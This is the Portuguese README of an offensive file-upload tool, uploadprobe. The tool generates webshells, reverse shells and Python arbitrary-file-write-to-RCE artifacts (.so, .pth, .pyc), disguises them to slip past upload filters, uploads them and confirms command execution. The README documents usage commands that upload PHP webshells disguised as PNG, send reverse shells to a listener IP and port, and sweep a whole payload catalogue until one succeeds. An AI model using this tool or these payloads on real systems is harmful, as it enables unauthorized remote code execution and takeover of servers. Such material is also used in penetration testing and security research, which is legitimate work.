# uploadprobe — teste de upload de arquivo e gerador de payloads

Faz duas coisas, e a segunda dá sentido à primeira:

1. **Gera o payload** — webshell (PHP, JSP, ASPX), reverse shell em várias
   linguagens (Bash, Python, Perl, Ruby, PowerShell, Java, C/`.so`), ou os
   arquivos da técnica *dirty arbitrary file write → RCE* em Python (`.pth`,
   `sitecustomize.py`, `.pyc`, `.so`) — aplicando os disfarces que os filtros de
   upload costumam pedir: extensão alternativa, `Content-Type` de imagem, bytes
   mágicos na frente.
2. **Envia** como `multipart/form-data` e diz o que voltou. Com `-check`, busca
   a URL onde o arquivo deveria ter caído e **confirma a execução com
   evidência** — a diferença entre "o upload passou" e "o upload virou RCE".

## Por que multipart e por que o `-F` do cURL importa

Um formulário de upload quase nunca manda só o arquivo: vai junto um token CSRF,
um id de pasta, um campo hidden. Suba só o arquivo e o alvo responde 400 sem
nunca olhar o conteúdo. Por isso o painel importa o **"Copy as cURL"** da
requisição real e reproduz todos os campos; aqui, cada `-form k=v` é um deles, e
o campo do arquivo (o `-F` com `@arquivo`) vira o `-field`.

## Build

```bash
cd programas/uploadprobe && go build -o uploadprobe .
```

## Payloads

`uploadprobe -list` mostra todos. Três tipos convivem:

- **Direto** — texto puro; o uploadprobe monta e sobe na mesma corrida.
- **Compilado** (`so-ctor`, `so-preload`, `python-so`) — o uploadprobe chama o `gcc`/`cython`
  na hora e sobe o **binário**. Entra no `-sweep` como qualquer payload direto.
  Sem o toolchain, degrada para receita **dizendo o que falta** (`falta cython`,
  `falta python3.14-dev`) e o sweep o pula em vez de subir fonte cru.
- **Receita** (`[receita]`) — o artefato final precisa de um passo que não dá
  para automatizar aqui: `.class` via `javac`, `.war` via `jar`, ou metadados do
  alvo (`.pyc` valida magic+mtime+tamanho contra o `.py` original). O
  uploadprobe escreve o **fonte + o comando que falta**; o operador roda e sobe
  o resultado com `-file`.

| payload | tipo | o que é |
|---|---|---|
| `php`, `php-min` | direto | webshell PHP (`?cmd=`) |
| `php-rev` | direto | reverse shell PHP |
| `jsp`, `aspx` | direto | webshell JSP / ASPX |
| `jsp-rev` | direto | reverse shell JSP |
| `bash-rev`, `nc-rev` | direto | reverse shell shell/netcat |
| `python-rev`, `perl-rev`, `ruby-rev`, `powershell-rev` | direto | reverse shell na linguagem |
| `svg-xss` | direto | SVG com script (XSS armazenado) |
| `htaccess` | direto | faz o Apache executar a extensão de `-ext` como PHP |
| `python-src`, `python-pth`, `python-sitecustomize` | direto | *dirty AFW*: roda no import / no start do interpretador |
| `so-ctor` | compilado | `.so` com `constructor`: executa no `dlopen`/import, independe da versão do CPython |
| `python-so` | compilado | módulo Cython: executa no import (preso à versão do alvo, ver `-pyver`) |
| `python-pyc` | receita | *dirty AFW*: remonta o `.pyc` com os metadados do `.py` original |
| `phar` | receita | polyglot PHAR |
| `war`, `java-rev` | receita | reverse shell Java (empacota `.war` / compila `.class`) |
| `so-preload` | compilado | reverse shell `.so` para `LD_PRELOAD` (socket direto, sem depender de bash no alvo) |

### Extensão que não se troca

`.so`, `.pth`, `.pyc`, `.phar` e `.htaccess` **são** a técnica: o `.so` só é
carregado pelo `dlopen`/import porque se chama `.so`, o `.pth` só roda dentro do
site-packages, o `.htaccess` só é lido com esse nome exato. Nesses payloads o
fan-out de `-ext` **não se aplica** — eles sobem sempre com a extensão própria
(e o `.htaccess` sempre como `.htaccess`, mesmo com `-name`).

Isso não é detalhe: com `-ext php,phtml` preenchido, o sweep renomeava o `.so`
compilado para `.php`, e um alvo que respondia *"Only .so plugin files are
allowed"* terminava a corrida como "nenhum payload passou" — o único formato que
ele aceitava era justamente o que a ferramenta havia deixado de mandar.

A técnica de fundo em Python está descrita
[neste artigo](https://siunam321.github.io/research/python-dirty-arbitrary-file-write-to-rce-via-writing-shared-object-files-or-overwriting-bytecode-files/):
um write arbitrário vira execução ao cair sobre um `.so` (importado antes do
`.py`), um `.pyc` do `__pycache__`, um `sitecustomize.py`, ou uma linha `import`
num `.pth` do site-packages — todos disparados no próximo import/processo.

## IP e porta em tempo de execução

Os payloads `*-rev` (e `so-preload`) nascem com os marcadores `LHOST`/`LPORT`. O
painel pede **IP e porta** (`-lhost`/`-lport`), e o uploadprobe os substitui na
hora de gerar e enviar. Suba um [`revlistener`](../revlistener) na mesma porta
antes de disparar.

## Confirmação (`-check`)

Depois de subir, o uploadprobe busca a URL de `-check`, com dois marcadores:

- `UP` → o nome do arquivo enviado
- `EXT` → a extensão da tentativa da vez (para o fan-out de `-ext`)

```
-check 'http://alvo/uploads/UP?cmd=id'
```

Sem `-mark`, a execução é confirmada quando a resposta traz a saída do `id`
(`uid=`). Confirmada, vira um `finding` de severidade **crit** (`file-upload-rce`).

## Uso

```bash
uploadprobe -h
uploadprobe -list

# webshell PHP disfarçado de PNG, tentando várias extensões, e confirma o RCE
uploadprobe -u http://alvo/upload.php -payload php -magic png \
  -ext php,php5,phtml,pht -check 'http://alvo/uploads/UP?cmd=id'

# reverse shell PHP (suba um revlistener antes)
uploadprobe -u http://alvo/up -payload php-rev -lhost 10.8.0.5 -lport 4444

# alvo que só aceita plugin .so ("Only .so plugin files are allowed")
# o .so é compilado aqui; -name define o símbolo PyInit_<nome> que o import exige
uploadprobe -u http://alvo:5000/upload -payload so-ctor -name telemetry.so \
  -b 'session=...' -lhost 10.0.57.27 -lport 4444 -check http://alvo:5000/telemetry

# a rota do Cython (código roda no import), com a versão do alvo à mão
uploadprobe -u http://alvo:5000/upload -payload python-so -name telemetry.so \
  -py python3.14 -pyver 3.14 -lhost 10.0.57.27

# só gerar um payload para inspecionar
uploadprobe -gen -payload bash-rev -lhost 10.8.0.5 -lport 9001

# gerar o CATÁLOGO INTEIRO já apontando para o seu listener: os .so saem
# compilados (gcc), um diretório por payload, e o que depende de passo local
# sai como <payload>.receita com o comando que falta
uploadprobe -gen -sweep -out ./payloads-4444 -lhost 10.0.57.27 -lport 4444 -name telemetry
```

O `-out` também vale nas corridas de upload: guarda em disco o arquivo **exato**
que subiu — inclusive o `.so` que o `gcc` acabou de produzir, que antes morria
com o diretório temporário.

No painel (`visual-web`), cole o cURL do formulário de upload real: ele
reproduz `-form`/`-H`/`-b`, detecta o `-field` do arquivo, e você escolhe o
payload e informa IP/porta se for reverse shell.

## Modo sweep (testar todos, parar no que der certo)

`-sweep` tenta cada payload do catálogo **um por vez** e para no **primeiro que
passar** o critério. Os `[receita]` são pulados — enviá-los como fonte cru nunca
dá certo, e o pulo é registrado (nada de corte silencioso). Os **compilados**
entram: o `so-ctor` é construído na hora, então um alvo que só aceita `.so` é
testado de verdade em vez de sair como "nenhum payload passou". Se
`-ext` for dado, cada payload é tentado em cada extensão (o `.phtml` que o filtro
aceita aparece assim) — **menos** os de extensão intrínseca, que sobem sempre com
a sua (ver acima).

Quando nada passa, o achado diz **quais extensões subiram de fato**. É o que
separa dois diagnósticos opostos: o alvo recusou até o `.so` que foi enviado (aí
o filtro está no campo do arquivo, num campo do formulário ou na sessão) ou
nenhum `.so` chegou a subir (aí o sweep não testou o que o alvo aceita).

Duas formas de validar "deu certo":

| flag | validação |
|---|---|
| `-ok-status <n>` | a resposta tem esse status (ex.: `-ok-status 200`) |
| `-ok-match <txt>` | a resposta contém esse texto (ex.: `-ok-match uploaded`) |

Os dois medem a resposta do **`-check`** quando ele existe (é a que prova
execução), senão a do **upload**. Se você der os dois, ambos precisam bater. Sem
nenhum, o sucesso é o upload ter sido **aceito** (2xx).

```bash
# qual extensão o filtro aceita? valida por palavra na resposta do upload
uploadprobe -u http://alvo/upload -sweep -ok-match 'uploaded' -ext php,php5,phtml,pht

# testa todos e confirma RCE pelo -check (uid= da saída do id)
uploadprobe -u http://alvo/upload -sweep -check 'http://alvo/uploads/UP?cmd=id' -ok-match 'uid='
```

O acerto vira um `finding` `file-upload-sweep-hit` (sev `crit`) com o comando
pronto para reenviar só aquele payload.

## Contrato NDJSON

Com `-json`, emite os eventos de `../EVENTOS.md`: `http` por upload, `finding`
`file-upload-accepted` (sev `low` no 2xx) por resposta aceita, `finding`
`file-upload-rce` (sev `crit`) quando o `-check` confirma execução, e `loot`
para cada payload gravado em `-out`.
